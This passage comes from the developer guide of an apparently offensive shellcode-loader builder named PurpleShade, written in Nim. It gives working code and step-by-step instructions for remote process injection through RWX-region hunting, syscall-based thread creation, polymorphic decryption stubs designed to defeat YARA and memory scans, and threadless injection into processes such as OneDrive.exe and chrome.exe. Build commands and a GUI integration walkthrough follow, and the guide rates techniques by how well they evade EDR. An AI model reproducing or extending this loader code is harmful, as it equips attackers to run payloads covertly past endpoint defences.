  # Hunt for RWX region (only needs stub size)
  let (hProcess, rwxAddr, rwxSize) = huntRwxTarget(RWX_TARGET_PROCESS, cast[SIZE_T](stub.len))
  if hProcess == 0 or rwxAddr == nil:
    quit(1)

  # Allocate RW memory for encrypted shellcode
  var shellcodeAddr: PVOID = nil
  var shellcodeSize = cast[SIZE_T](encryptedShellcode.len)
  discard NtAllocateVirtualMemory(hProcess, addr shellcodeAddr, 0,
                                   addr shellcodeSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)

  # Write encrypted shellcode to RW
  var bytesWritten: SIZE_T
  discard NtWriteVirtualMemory(hProcess, shellcodeAddr, addr encryptedShellcode[0],
                                cast[SIZE_T](encryptedShellcode.len), addr bytesWritten)

  # Patch stub and write to existing RWX
  patchCaroKannStub(stub, shellcodeAddr, shellcode.len, xorKey)
  discard NtWriteVirtualMemory(hProcess, rwxAddr, addr stub[0],
                                cast[SIZE_T](stub.len), addr bytesWritten)

  # Create remote thread at stub
  var hThread: HANDLE
  discard NtCreateThreadEx(addr hThread, 0x1FFFFF, nil, hProcess,
                            rwxAddr, nil, 0, 0, 0, 0, nil)

# Mode 2: Direct RWX Injection (small payloads)
elif USE_RWX_HUNT and not USE_CARO_KANN:
  when defined(VERBOSE):
    echo "[*] Using RWX Hunting injection"
    echo &"[*] Target: {RWX_TARGET_PROCESS}"

  # Hunt for RWX region (needs full shellcode size)
  let (hProcess, rwxAddr, rwxSize) = huntRwxTarget(RWX_TARGET_PROCESS, cast[SIZE_T](shellcode.len))
  if hProcess == 0 or rwxAddr == nil:
    quit(1)

  # Write shellcode to existing RWX
  when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
    var bytesWritten: SIZE_T
    discard NtWriteVirtualMemory(hProcess, rwxAddr, addr shellcode[0],
                                  cast[SIZE_T](shellcode.len), addr bytesWritten)
  else:
    # WinAPI fallback
    var bytesWritten: SIZE_T
    if WriteProcessMemory(hProcess, rwxAddr, addr shellcode[0],
                          cast[SIZE_T](shellcode.len), addr bytesWritten) == 0:
      quit(1)

  # Create remote thread
  var hThread: HANDLE
  when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
    discard NtCreateThreadEx(addr hThread, 0x1FFFFF, nil, hProcess,
                              rwxAddr, nil, 0, 0, 0, 0, nil)
  else:
    # WinAPI fallback
    hThread = CreateRemoteThread(hProcess, nil, 0,
                                  cast[LPTHREAD_START_ROUTINE](rwxAddr), nil, 0, nil)
```

**Step 5: Add CLI options**

```nim
# In entry/main.nim
of "--rwx-hunt":
  config.rwxHunt = true
# RWX hunt uses --inject-process for target (no separate --rwx-target)

# In builder/all_builder.nim
type BuildConfig = object
  rwxHunt: bool
  injectProcess: string  # Used by both regular injection AND RWX hunt
  # ... other fields

# Add compile flag
if config.rwxHunt:
  compileFlags.add(" -d:rwxHunt")

# Inject target process name (uses --inject-process value)
let rwxTargetProcess = if config.injectProcess != "": config.injectProcess
                       else: "OneDrive.exe"
modifiedSource = modifiedSource.replace(
  "const RWX_TARGET_PROCESS {.strdefine.} = \"OneDrive.exe\"",
  &"const RWX_TARGET_PROCESS = \"\"\"{rwxTargetProcess}\"\"\""
)
```

**Step 6: Add to module list**

```python
# In generate_single.py
MODULES = [
    # ...
    "injection/carokann_wth.nim",
    "injection/rwx_hunter.nim",  # Add here
    "loader/execution.nim",
    # ...
]
```

**Step 7: Test all three modes**

```bash
# Regenerate and build
python generate_single.py
nim c -d:release purpleshade_single.nim

# Test 1: RWX hunting with indirect syscalls
./purpleshade_builder.exe build -i calc.bin -o test_rwx_syscalls.exe \
  --rwx-hunt --inject-process "OneDrive.exe" --indirect-syscalls --debug

# Test 2: RWX hunting with WinAPI fallback
./purpleshade_builder.exe build -i calc.bin -o test_rwx_winapi.exe \
  --rwx-hunt --inject-process "OneDrive.exe" --debug

# Test 3: RWX hunting + Caro-Kann hybrid (large payloads)
./purpleshade_builder.exe build -i beacon.bin -o test_rwx_hybrid.exe \
  --rwx-hunt --inject-process "chrome.exe" --caro-kann --indirect-syscalls --debug

# Execute
./test_rwx_syscalls.exe
# [*] RWX hunting target: OneDrive.exe
# [+] Found OneDrive.exe (PID: 1664)
# [*] Scanning for RWX region >= 276 bytes...
# [+] Found RWX region: 0x000001E3B4A50000 (65536 bytes)
# [+] Shellcode executed successfully
```

**Key Design Decisions:**

1. **Three-mode support:** Syscalls preferred, but WinAPI fallback ensures compatibility
2. **Targeted enumeration:** Find specific process by name (no full scan) for minimal EDR telemetry
3. **Early termination:** Stop at first suitable RWX region (no full memory scan)
4. **Hybrid approach:** Support both direct injection (small payloads) and Caro-Kann hybrid (large payloads)
5. **Type safety:** Used ULONG for constants to match MEMORY_BASIC_INFORMATION structure
6. **Permission completeness:** Added PROCESS_CREATE_THREAD to avoid access denied errors

**Evasion Benefits:**

- **No new RWX allocations** - Bypasses most critical EDR telemetry event
- **Stealth rating:** 9/10 (9.5/10 with indirect syscalls)
- **Target flexibility:** Works with any process containing RWX memory (browsers, OneDrive, etc.)
- **Hybrid capability:** Caro-Kann stub fits in small RWX regions, encrypted payload in separate RW

---

### Example 4: Caro-Inline Integration Pattern (17 Technique Combinations)

**Goal:** Understand how Caro-Inline integrates with existing injection techniques and how to add Caro-Inline support to new techniques

**Background:**

Caro-Inline is a runtime polymorphic variant of Caro-Kann memory scan evasion that:
- Generates unique decryption stub every execution (defeats YARA)
- Uses XOR32 DWORD-aligned encryption (vs single-byte XOR)
- Allocates separate RW (encrypted shellcode) and RX (stub) memory regions (no RWX)
- Compatible with 17 technique combinations (vs 9 for static Caro-Kann)
- Status: ⚠️ EXPERIMENTAL - not fully tested for stability

**Core Function:**

```nim
# In crypto/carokann_inline.nim
proc setupCaroKannXor2*(shellcode: seq[byte], xorKey: uint32, sleepMs: int): (PVOID, int) =
  ## Caro-Kann Inline (polymorphic) setup
  ##
  ## Returns: (stubAddr, stubSize) - pointer to RX decryptor stub and its size
  ##
  ## What it does:
  ## 1. XOR32 encrypt shellcode with random DWORD-aligned key
  ## 2. Allocate RW memory, write encrypted shellcode
  ## 3. Generate runtime polymorphic stub (176-244 bytes, varies):
  ##    - Random NOP sled (0-32 bytes)
  ##    - Random garbage instructions (0-16 bytes)
  ##    - Random stack frame setup (0x20-0x80 bytes)
  ##    - Sleep call (configurable ms)
  ##    - XOR32 decryption loop
  ##    - Memory protection change (RW → RX)
  ##    - Jump to decrypted shellcode
  ## 4. Allocate RX memory, write polymorphic stub
  ## 5. Return (stubAddr, stubSize)

  # ... implementation ...
  return (stubAddr, stubData.len)
```

**Integration Pattern for Existing Techniques:**

Step-by-step guide to add Caro-Inline support to an injection technique:

**Step 1: Add conditional block to technique module**

```nim
# In injection/my_technique.nim

when USE_MY_TECHNIQUE:
  # ... existing code ...

  # Add Caro-Inline variant
  when USE_CARO_INLINE:
    proc myTechniqueCaroInline*(shellcode: seq[byte], ...): bool =
      when defined(VERBOSE):
        echo "[*] My Technique + Caro-Inline (polymorphic)"

      # 1. Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      when defined(VERBOSE):
        echo &"[*] XOR key: {xorKey:#x}"

      # 2. Setup Caro-Inline
      let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
      if stubAddr == nil:
        when defined(VERBOSE):
          echo "[!] setupCaroKannXor2 failed"
        return false

      when defined(VERBOSE):
        echo &"[+] Caro-Inline stub: {stubSize} bytes at {cast[ByteAddress](stubAddr):#x}"

      # 3. Use stubAddr in your technique (instead of shellcode address)
      # Example: Remote injection
      var hThread: HANDLE
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        let status = NtCreateThreadEx(
          addr hThread,
          0x1FFFFF,
          nil,
          hProcess,
          stubAddr,  # ← Point to stub, not shellcode!
          nil,
          0, 0, 0, 0,
          nil
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateThreadEx failed: {status:#x}"
          return false
      else:
        # WinAPI fallback
        hThread = CreateRemoteThread(
          hProcess,
          nil,
          0,
          cast[LPTHREAD_START_ROUTINE](stubAddr),  # ← Point to stub
          nil,
          0,
          nil
        )
        if hThread == 0:
          when defined(VERBOSE):
            echo "[!] CreateRemoteThread failed"
          return false

      when defined(VERBOSE):
        echo "[+] Remote thread created - stub will decrypt and execute"
        echo "[*] Memory layout: RW encrypted shellcode + RX polymorphic stub (no RWX!)"

      return true
```

**Step 2: Integrate into loader/execution.nim**

```nim
# In loader/execution.nim

# Add combination check (hierarchical - most specific first)
when USE_MY_TECHNIQUE and USE_CARO_INLINE:
  # DUAL COMBO: My Technique + Caro-Inline
  when defined(VERBOSE):
    echo "[*] My Technique + Caro-Inline mode"

  if not myTechniqueCaroInline(shellcode, ...):
    when defined(VERBOSE):
      echo "[!] My Technique + Caro-Inline failed"
    quit(1)

  when defined(VERBOSE):
    echo "[+] Payload execution complete"

elif USE_MY_TECHNIQUE:
  # SINGLE: My Technique only (plain variant)
  when defined(VERBOSE):
    echo "[*] My Technique mode (plain)"

  if not myTechniquePlain(shellcode, ...):
    when defined(VERBOSE):
      echo "[!] My Technique failed"
    quit(1)
```

**Step 3: Add syscalls (if using syscall mode)**

```nim
# In syscalls/definitions.nim

# Update initialization to include Caro-Inline syscalls
when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
  proc initSyscalls() =
    # ... base syscalls ...

    # Caro-Inline specific syscalls
    when USE_CARO_INLINE:
      resolveSyscall("NtAllocateVirtualMemory")  # For RW and RX allocations (2x)
      resolveSyscall("NtProtectVirtualMemory")   # For RW → RX after decryption

      # Technique-specific syscalls
      when USE_MY_TECHNIQUE:
        resolveSyscall("NtCreateThreadEx")  # If creating remote thread
        resolveSyscall("NtOpenProcess")     # If remote injection
        # Add other technique-specific syscalls
```

**Step 4: Add CLI flag handling**

```nim
# In entry/main.nim (if new technique, already done for existing)

of "--my-technique":
  config.myTechnique = true

# No separate flag needed - --caro-inline works with all techniques

# In builder/all_builder.nim

if config.myTechnique:
  compileFlags.add(" -d:myTechnique")

if config.caroInline:  # Already exists
  compileFlags.add(" -d:caroInline")
```

**Step 5: Test the integration**

```bash
# Regenerate and build
python generate_single.py
nim c -d:release purpleshade.nim

# Test combination
./purpleshade_builder.exe build -i calc.bin -o test.exe \
  --my-technique --caro-inline --indirect-syscalls --debug

# Execute and verify output
./test.exe
# [*] My Technique + Caro-Inline mode
# [*] XOR key: 0x...
# [+] Caro-Inline stub: 182 bytes at 0x...
# [+] Remote thread created - stub will decrypt and execute
# [*] Memory layout: RW encrypted shellcode + RX polymorphic stub (no RWX!)
# [+] Payload execution complete
```

**Real-World Example: Threadless + Caro-Inline (Recently Added)**

Let's look at how Threadless injection was integrated with Caro-Inline:

**File:** `injection/threadless.nim` (lines 248-273)

```nim
when USE_THREADLESS:
  when USE_CARO_INLINE:
    # Threadless + Caro-Inline combination
    proc generateLoaderWithCaroInline*(
      caroInlineStub: seq[byte],
      targetExport: string = "NtTestAlert"
    ): bool =
      ## Generates 56-byte threadless loader shellcode that:
      ## 1. Allocates RW + RX memory in target process
      ## 2. Writes Caro-Inline stub + encrypted shellcode
      ## 3. Calls stub → decrypt → execute

      when defined(VERBOSE):
        echo "[*] Using Threadless + Caro-Inline combination"
        echo &"[*] Caro-Inline stub: {caroInlineStub.len} bytes"

      # Build threadless loader shellcode (56 bytes)
      var loader: array[56, byte] = [
        # ... 56 bytes of shellcode that:
        # - Allocates RW memory
        # - Writes caroInlineStub
        # - Allocates RX memory
        # - Calls stub
      ]

      # Patch loader with stub address and size
      # ... patching logic ...

      when defined(VERBOSE):
        echo "[+] Threadless loader: {loader.len} bytes"

      return true
```

**Integration in execution.nim** (lines 2590-2650):

```nim
when USE_THREADLESS and USE_CARO_INLINE:
  when defined(VERBOSE):
    echo "[*] Threadless + Caro-Inline injection mode"

  # 1. Setup Caro-Inline
  var xorKey: uint32 = cast[uint32](rand(high(int)))
  let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)

  # 2. Generate threadless loader
  let success = generateLoaderWithCaroInline(
    cast[seq[byte]](toSeq(0..<stubSize).mapIt(
      cast[ptr UncheckedArray[byte]](stubAddr)[it]
    ))
  )

  # 3. Hook export in target process
  # ... threadless injection code ...

  when defined(VERBOSE):
    echo "[+] Threadless + Caro-Inline complete"
    echo "[*] Export hook will trigger Caro-Inline stub"
```

**Why This Pattern Works:**

1. **Modularity:** Each technique module handles its own Caro-Inline variant
2. **Reusability:** `setupCaroKannXor2()` is called the same way by all techniques
3. **Consistency:** All combinations follow same hierarchical check pattern
4. **Maintainability:** Adding new technique = follow same 5-step pattern
5. **Conditional Compilation:** Only requested combinations compile into binary

**Caro-Inline Combination Coverage (17 Total):**

For complete list with flows and syscall details, see `CARO_INLINE_TECHNIQUES.md`:

**Local Execution (8 combinations):**
1. Plain Caro-Inline
2. Module Stomping + Caro-Inline
3. Fibers + Caro-Inline
4. Manual Fibers + Caro-Inline
5. Fibers + Module Stomping + Caro-Inline
6. Manual Fibers + Module Stomping + Caro-Inline
7. Callbacks (Enum*) + Caro-Inline
8. Module Stomping + Callbacks + Caro-Inline

**Remote Execution (9 combinations):**
1. Spawn Process + Caro-Inline
2. Inject Process + Caro-Inline
3. Process Hollowing + Caro-Inline
4. Thread Hijacking (WTH) + Caro-Inline
5. RWX Hunting + Caro-Inline
6. Worker Factory + Caro-Inline
7. Pool Party TP_WAIT + Caro-Inline
8. Threadless + Caro-Inline
9. Threadless + Module Stomping + Caro-Inline

**Adding Your Own Technique:**

Follow the 5-step pattern above, then:
- Document in `CARO_INLINE_TECHNIQUES.md`
- Update `STRUCTURE.md` feature combinations section
- Add to GUI (`purpleshade_gui.html`) following MODULE_GUIDE GUI section
- Test all combinations (plain, + syscalls, + module stomping, etc.)

---

## GUI Integration (purpleshade_gui.html)

When adding a new feature to PurpleShade, you should also integrate it into the GUI to provide a visual interface for configuration. This section covers how to properly add GUI support for new modules.

### Overview

The GUI (`purpleshade_gui.html`) is a single-file web interface that:
- Displays all available features as checkboxes/inputs
- Shows real-time API/syscall lists based on selected features
- Generates flow diagrams showing execution steps
- Builds the command-line string for the builder

**Key principle:** The GUI must accurately reflect what APIs/syscalls are actually used by the loader code, so that blue teams can build accurate detection rules.

### GUI Integration Checklist

When adding a new feature, follow these steps in order:

#### 1. Add State Variable

**Location:** Line ~585 (inside `const state = {` object)

Add your feature's state with appropriate default value:

```javascript
const state = {
    inputFile: 'calc.bin',
    outputFile: 'payload.exe',
    // ... existing fields ...
    fibers: false,
    fibersManual: false,  // ← Add your feature here
    caroKann: false,
    // ... other fields ...
};
```

**Naming Convention:**
- Use camelCase: `fibersManual`, `rwxHunt`, `enumMonitors`
- Boolean for toggles, string for text inputs
- Match the naming style of existing features

#### 2. Add HTML Checkbox/Input

**Location:** Line ~220-320 (inside the "Execution Methods" section)

Add your checkbox with proper structure:

```html
<!-- Main checkbox -->
<label id="fibersLabel" class="flex items-center p-3 bg-gray-700 rounded-lg cursor-pointer hover:bg-gray-650 transition tooltip"
       data-tooltip="Description shown on hover">
    <input type="checkbox" id="fibers" class="w-5 h-5 rounded">
    <span class="ml-3 flex-1">
        <span class="font-medium">Feature Name</span>
        <span class="block text-sm text-gray-400">Brief description</span>
    </span>
    <span class="text-xs bg-blue-500 text-white px-2 py-1 rounded">Local Only</span>
</label>

<!-- Sub-option (if needed) -->
<div id="fibersManualContainer" class="ml-8 hidden">
    <label class="flex items-center p-3 bg-gray-600 rounded-lg cursor-pointer hover:bg-gray-550 transition tooltip"
           data-tooltip="Sub-option description">
        <input type="checkbox" id="fibersManual" class="w-4 h-4 rounded">
        <span class="ml-3 flex-1">
            <span class="font-medium text-sm">Sub-option Name</span>
            <span class="block text-xs text-gray-400">Sub-option brief</span>
        </span>
    </label>
</div>
```

**Important:**
- ID must match the state variable name: `id="fibersManual"` for `state.fibersManual`
- Use `bg-gray-700` for main options, `bg-gray-600` for sub-options
- Badge colors: `bg-blue-500` (Local), `bg-purple-500` (Remote), `bg-green-500` (Stealth)
- Sub-options start with `class="ml-8 hidden"` and are shown/hidden by parent

#### 3. Add Event Listeners

**Location:** Line ~1330-1430 (inside `attachEventListeners()` function)

Add event listeners for your checkboxes:

```javascript
// Main checkbox with show/hide logic for sub-option
document.getElementById('fibers').addEventListener('change', (e) => {
    state.fibers = e.target.checked;

    // Show/hide sub-option container
    const manualContainer = document.getElementById('fibersManualContainer');
    if (state.fibers) {
        manualContainer.classList.remove('hidden');
    } else {
        manualContainer.classList.add('hidden');
        state.fibersManual = false;  // Reset sub-option
        document.getElementById('fibersManual').checked = false;
    }

    validateTechniques();  // If feature has compatibility rules
    updatePreview();  // ALWAYS call this to refresh display
});

// Sub-option checkbox
document.getElementById('fibersManual').addEventListener('change', (e) => {
    state.fibersManual = e.target.checked;
    updatePreview();  // ALWAYS call this
});
```

**Critical Rules:**
- **ALWAYS call `updatePreview()`** at the end of event handlers
- Call `validateTechniques()` if your feature has incompatibilities with others
- Reset child options when parent is unchecked
- Never forget to update both checkbox state and visual state

#### 4. Add APIs to winapiData/syscallData

**Location:** Line ~1215 (winapiData object) or Line ~1180 (syscallData object)

Add the APIs/syscalls that your feature actually uses:

```javascript
const winapiData = {
    base: ['GetProcAddress', 'LoadLibraryA'],
    localAlloc: ['VirtualAlloc', 'VirtualProtect'],
    // ... existing entries ...
    fibers: ['ConvertThreadToFiber', 'CreateFiber', 'SwitchToFiber', 'DeleteFiber', 'VirtualFree'],
    // ↑ Add your feature's APIs here
    caroKann: ['CreateThread'],
    // ...
};

// ⚠️ NOTE: As of v59-v60+, syscallData uses technique-specific structure
// to reflect conditional initialization optimization. See purpleshade_gui.html
// for the complete updated structure.

const syscallData = {
    // Technique-specific syscall lists (optimized)
    plainRemote: {
        spawn: ['NtAllocateVirtualMemory', 'NtWriteVirtualMemory', 'NtProtectVirtualMemory', 'NtCreateThreadEx'],  // 4
        inject: ['NtOpenProcess', 'NtAllocateVirtualMemory', 'NtWriteVirtualMemory', 'NtProtectVirtualMemory', 'NtCreateThreadEx']  // 5
    },
    wth: ['NtOpenProcess', 'NtAllocateVirtualMemory', 'NtProtectVirtualMemory', 'NtWriteVirtualMemory',
          'NtQuerySystemInformation', 'NtOpenThread', 'NtGetContextThread', 'NtReadVirtualMemory'],  // 8
    poolParty: ['NtOpenProcess', 'NtQueryInformationProcess', 'NtDuplicateObject', 'NtQueryObject',
               'NtAssociateWaitCompletionPacket'],  // 5 (100% efficiency!)
    workerFactory: {
        plain: ['NtWriteVirtualMemory', 'NtQueryInformationWorkerFactory'],  // 2 syscalls minimum!
        withRWX: ['NtQueryVirtualMemory', 'NtWriteVirtualMemory', 'NtQueryInformationWorkerFactory'],  // 3
        withCaroKann: ['NtAllocateVirtualMemory', 'NtWriteVirtualMemory', 'NtQueryInformationWorkerFactory']  // 3
    },
    fibers: {
        plain: ['NtAllocateVirtualMemory'],  // 1 syscall only!
        caroKann: ['NtAllocateVirtualMemory', 'NtProtectVirtualMemory']  // 2
    },
    // ↑ Add your feature's syscalls here following the technique-specific pattern
    // Key principle: Only list syscalls that are CONDITIONALLY INITIALIZED
};
```

**How to determine which APIs to list:**
1. Read your Nim module code (e.g., `injection/fibers.nim`)
2. List every WinAPI function called (for winapiData)
3. List every syscall used (for syscallData)
4. Separate by syscall mode vs WinAPI mode
5. **Only list APIs that are ACTUALLY called** - accuracy is critical for detection rules

#### 5. Update API Display Logic

**Location:** Line ~1950-2090 (inside `updateSyscalls()` function)

Add logic to include/exclude your feature's APIs based on state:

```javascript
function updateSyscalls() {
    const isRemote = state.execMode !== 'local';
    const usingSyscalls = state.syscallMode !== 'winapi';

    let apis = [];

    // Syscalls section
    if (usingSyscalls) {
        let syscalls = [...syscallData.base];

        if (isRemote) {
            syscalls.push(...syscallData.remote);
            // ... remote logic ...
        } else {
            // Local execution
            if (!state.fibers && !state.enumMonitors && !state.enumFonts &&
                !state.enumLocales && !state.caroKann) {
                // Plain local uses QueueUserAPC (not used with fibers or callbacks)
                syscalls.push(...syscallData.localAPC);
            }
            // ↑ Add your feature to exclusion conditions
        }

        syscalls.forEach(name => {
            apis.push({ name, type: 'syscall', category: '' });
        });
    }

    // WinAPI section
    let winapiFuncs = [...winapiData.base];

    if (!usingSyscalls) {
        // WinAPI mode
        if (isRemote) {
            // ... remote logic ...
        } else {
            winapiFuncs.push(...winapiData.localAlloc);
            if (!state.fibers && !state.caroKann && !state.enumMonitors &&
                !state.enumFonts && !state.enumLocales) {
                // Plain local WinAPI execution
                winapiFuncs.push('CreateThread', 'WaitForSingleObject');
            }
            // ↑ Exclude thread APIs when using fibers
        }
    } else {
        // Syscalls mode still uses some WinAPI
        if (isRemote) {
            // ...
        } else {
            // Local with syscalls
            if (!state.fibers && !state.caroKann && !state.enumMonitors &&
                !state.enumFonts && !state.enumLocales) {
                winapiFuncs.push(...winapiData.localAPC);
            }
        }
    }

    // Feature-specific APIs (after main logic)
    if (state.fibers && !isRemote) {
        if (!state.fibersManual) {
            // Normal fibers use WinAPI fiber calls
            winapiFuncs.push(...winapiData.fibers);
        } else {
            // Manual fibers only use VirtualFree
            if (!winapiFuncs.includes('VirtualFree')) {
                winapiFuncs.push('VirtualFree');
            }
        }
    }
    // ↑ Add your feature's API logic here

    // Remove duplicates and display
    const uniqueWinAPI = [...new Set(winapiFuncs)];
    uniqueWinAPI.forEach(name => {
        apis.push({ name, type: 'winapi', category: '' });
    });

    // Generate HTML and update DOM
    // ...
}
```

**Common Patterns:**
- **Mutual exclusion:** `if (!state.fibers && !state.enumMonitors)` - don't show thread APIs when using alternative execution
- **Feature-specific addition:** `if (state.fibers) { winapiFuncs.push(...) }` - add your feature's APIs
- **Mode variants:** Check `state.fibersManual` to show different APIs for different modes

#### 6. Add Flow Diagrams

**Location:** Line ~636-1043 (inside `const flowData = {` object)

Add execution flow steps for your feature:

```javascript
const flowData = {
    local: {
        plain: [ /* ... */ ],
        // ... existing flows ...

        // Add your feature's flow
        fibersManual: [
            'Initialize process',
            'Decode shellcode',
            'Allocate RWX memory for shellcode (VirtualAlloc or NtAllocateVirtualMemory)',
            'Write shellcode to memory',
            'Allocate RW memory for fiber stack - 64KB (VirtualAlloc or NtAllocateVirtualMemory)',
            'Setup manual fiber context (target RSP, target RIP)',
            'Perform direct stack pivot - NO WINAPI FIBER CALLS!',
            'Shellcode executes in new stack context',
            'Cleanup (VirtualFree × 2)'
        ],

        // Add variant flows for combinations
        fibersManualCaroKann: [
            'Initialize process',
            'XOR encrypt shellcode with random key',
            'Allocate RW memory for encrypted shellcode (NtAllocateVirtualMemory)',
            'Write encrypted shellcode to memory',
            'Load and patch Caro-Kann decryptor stub (1536 bytes)',
            'Allocate RW memory for decryptor stub (NtAllocateVirtualMemory)',
            'Write patched stub to memory',
            'Protect stub to RX (VirtualProtect or NtProtectVirtualMemory)',
            'Allocate RW memory for fiber stack - 64KB (NtAllocateVirtualMemory)',
            'Setup manual fiber context pointing to decryptor stub',
            'Perform direct stack pivot - NO WINAPI FIBER CALLS!',
            'Stub executes in new stack (MAXIMUM STEALTH)',
            'Stub sleeps {SLEEP}ms to evade memory scans',
            'Stub XOR decrypts shellcode in place',
            'Stub protects shellcode memory to RX',
            'Stub jumps to decrypted shellcode',
            'Cleanup'
        ],
        // ... more combinations ...
    },
    remote: {
        // ... remote flows ...
    }
};
```

**Flow Best Practices:**
- Be specific: `'Allocate RWX memory for shellcode'` not `'Allocate memory'`
- Include API names in parentheses: `'(VirtualAlloc or NtAllocateVirtualMemory)'`
- Show the "why": `'Plain local uses QueueUserAPC (not used with fibers)'`
- Add excitement for stealth: `'NO WINAPI FIBER CALLS!'`, `'MAXIMUM STEALTH'`
- Use placeholder syntax: `'{SLEEP}ms'` for dynamic values

#### 7. Update Flow Selection Logic

**Location:** Line ~2150-2310 (inside `updateFlow()` function)

Add logic to select your flow based on feature combinations:

```javascript
function updateFlow() {
    const isRemote = state.execMode !== 'local';
    let flow = [];

    // ... initialization steps ...

    if (!isRemote) {
        // Local execution flows
        if (state.moduleStomp && state.caroKann && state.enumMonitors) {
            flow.push(...flowData.local.moduleStompCaroKannEnumMonitors);
        // ... more module stomping combinations ...

        // Fibers combinations (check for your feature here)
        } else if (state.fibers && state.moduleStomp && state.caroKann) {
            if (state.fibersManual) {
                flow.push(...flowData.local.fibersManualModuleStompCaroKann);
            } else {
                flow.push(...flowData.local.fibersModuleStompCaroKann);
            }
        } else if (state.fibers && state.moduleStomp) {
            if (state.fibersManual) {
                flow.push(...flowData.local.fibersManualModuleStomp);
            } else {
                flow.push(...flowData.local.fibersModuleStomp);
            }
        } else if (state.fibers && state.caroKann) {
            if (state.fibersManual) {
                flow.push(...flowData.local.fibersManualCaroKann);
            } else {
                flow.push(...flowData.local.fibersCaroKann);
            }
        } else if (state.fibers) {
            if (state.fibersManual) {
                flow.push(...flowData.local.fibersManual);
            } else {
                flow.push(...flowData.local.fibers);
            }
        }
        // ↑ Add your feature's flow selection here

        // ... other features ...
    } else {
        // Remote execution flows
        // ...
    }

    // Display flow
    // ...
}
```

**Flow Selection Rules:**
- **Order matters:** Most specific combinations first, plain feature last
- **Check sub-options:** Use nested `if` to check variants like `state.fibersManual`
- **Follow precedence:** Module Stomping > Fibers > Caro-Kann > Callbacks > Plain

#### 8. Update Command Builder

**Location:** Line ~2514-2590 (inside `updateCommand()` function)

Add your feature's CLI flag to the generated command:

```javascript
function updateCommand() {
    let cmd = `./purpleshade_builder.exe build -i ${state.inputFile} -o ${state.outputFile}`;

    // ... output format, execution mode, targets ...

    // Execution methods
    if (state.moduleStomp) {
        // ...
    }

    // Add your feature's flag
    if (state.fibers) {
        if (state.fibersManual) {
            cmd += ` --fibers-manual`;  // Only add manual flag
        } else {
            cmd += ` --fibers`;  // Only add normal flag
        }
    }
    // ↑ Handle mutual exclusion for variants

    if (state.caroKann) {
        cmd += ` --caro-kann`;
        if (state.caroSleep != 10000) {
            cmd += ` --caro-sleep ${state.caroSleep}`;
        }
    }

    // ... rest of command ...

    document.getElementById('commandOutput').textContent = cmd;
}
```

**Command Builder Rules:**
- Match CLI flag names exactly: `--fibers-manual` not `--fibersManual`
- Handle mutual exclusion: Don't add both `--fibers` and `--fibers-manual`
- Only add non-default values: Check against defaults before adding parameters
- Maintain flag order: Execution > Syscalls > Encryption > Evasion

### Common Pitfalls and Debugging

#### Issue: APIs/Flow don't update when checkbox is clicked

**Cause:** Missing `updatePreview()` call in event listener

**Fix:**
```javascript
document.getElementById('myFeature').addEventListener('change', (e) => {
    state.myFeature = e.target.checked;
    updatePreview();  // ← MUST call this!
});
```

#### Issue: JavaScript error `Cannot read properties of null`

**Cause:** Using wrong ID for `getElementById()`

**Fix:** Verify HTML element ID matches JavaScript exactly:
```html
<label id="processHollowingLabel">  <!-- ← Correct ID -->
```
```javascript
const label = document.getElementById('processHollowingLabel');  // ← Must match
```

#### Issue: Checkbox triggers but APIs don't show

**Cause:** Missing entry in `winapiData` or `syscallData`

**Fix:** Add your feature's APIs to the data objects (Step 4)

#### Issue: Wrong APIs shown for my feature

**Cause:** Incorrect conditions in `updateSyscalls()` logic

**Fix:** Check exclusion conditions - ensure your feature is added to `if (!state.fibers && !state.myFeature && ...)`

#### Issue: Command shows both `--fibers` and `--fibers-manual`

**Cause:** Not handling mutual exclusion in command builder

**Fix:**
```javascript
// Wrong:
if (state.fibers) cmd += ` --fibers`;
if (state.fibersManual) cmd += ` --fibers-manual`;

// Correct:
if (state.fibers) {
    if (state.fibersManual) {
        cmd += ` --fibers-manual`;
    } else {
        cmd += ` --fibers`;
    }
}
```

#### Issue: Browser shows old version after changes

**Cause:** Browser caching

**Fix:** Hard refresh - `Ctrl+F5` (Windows) or `Cmd+Shift+R` (Mac)

### Testing Your GUI Changes

After implementing GUI integration, test thoroughly:

```bash
# 1. Open GUI in browser
start purpleshade_gui.html

# 2. Test checkbox behavior
# - Click your checkbox → verify it checks
# - Uncheck → verify it unchecks
# - Check sub-option → verify parent enables it
# - Uncheck parent → verify sub-option resets

# 3. Test API list
# - Check feature → verify correct APIs appear
# - Combine with syscalls → verify correct syscall list
# - Combine with other features → verify no conflicts

# 4. Test flow diagram
# - Check feature → verify flow appears and is accurate
# - Combine features → verify correct combination flow

# 5. Test command output
# - Check feature → verify flag appears
# - Check variant → verify only variant flag appears
# - Copy command and test it actually works:
./purpleshade_builder.exe build -i calc.bin -o test.exe --fibers-manual --debug
./test.exe

# 6. Test browser console
# - Press F12 to open console
# - Check for JavaScript errors when clicking checkboxes
# - All actions should work without errors
```

### GUI Integration Example: Manual Fibers

Here's a complete real-world example from implementing `--fibers-manual`:

**1. State variable (line 600):**
```javascript
fibers: false,
fibersManual: false,
```

**2. HTML (line 246):**
```html
<div id="fibersManualContainer" class="ml-8 hidden">
    <label class="flex items-center p-3 bg-gray-600 rounded-lg cursor-pointer hover:bg-gray-550 transition tooltip"
           data-tooltip="Manual fiber implementation with direct stack pivot">
        <input type="checkbox" id="fibersManual" class="w-4 h-4 rounded">
        <span class="ml-3 flex-1">
            <span class="font-medium text-sm">Manual Fibers (Stack Pivot)</span>
            <span class="block text-xs text-gray-400">No WinAPI fiber calls - direct stack pivot</span>
        </span>
    </label>
</div>
```

**3. Event listeners (line 1406):**
```javascript
document.getElementById('fibers').addEventListener('change', (e) => {
    state.fibers = e.target.checked;
    const manualContainer = document.getElementById('fibersManualContainer');
    if (state.fibers) {
        manualContainer.classList.remove('hidden');
    } else {
        manualContainer.classList.add('hidden');
        state.fibersManual = false;
        document.getElementById('fibersManual').checked = false;
    }
    validateTechniques();
    updatePreview();
});

document.getElementById('fibersManual').addEventListener('change', (e) => {
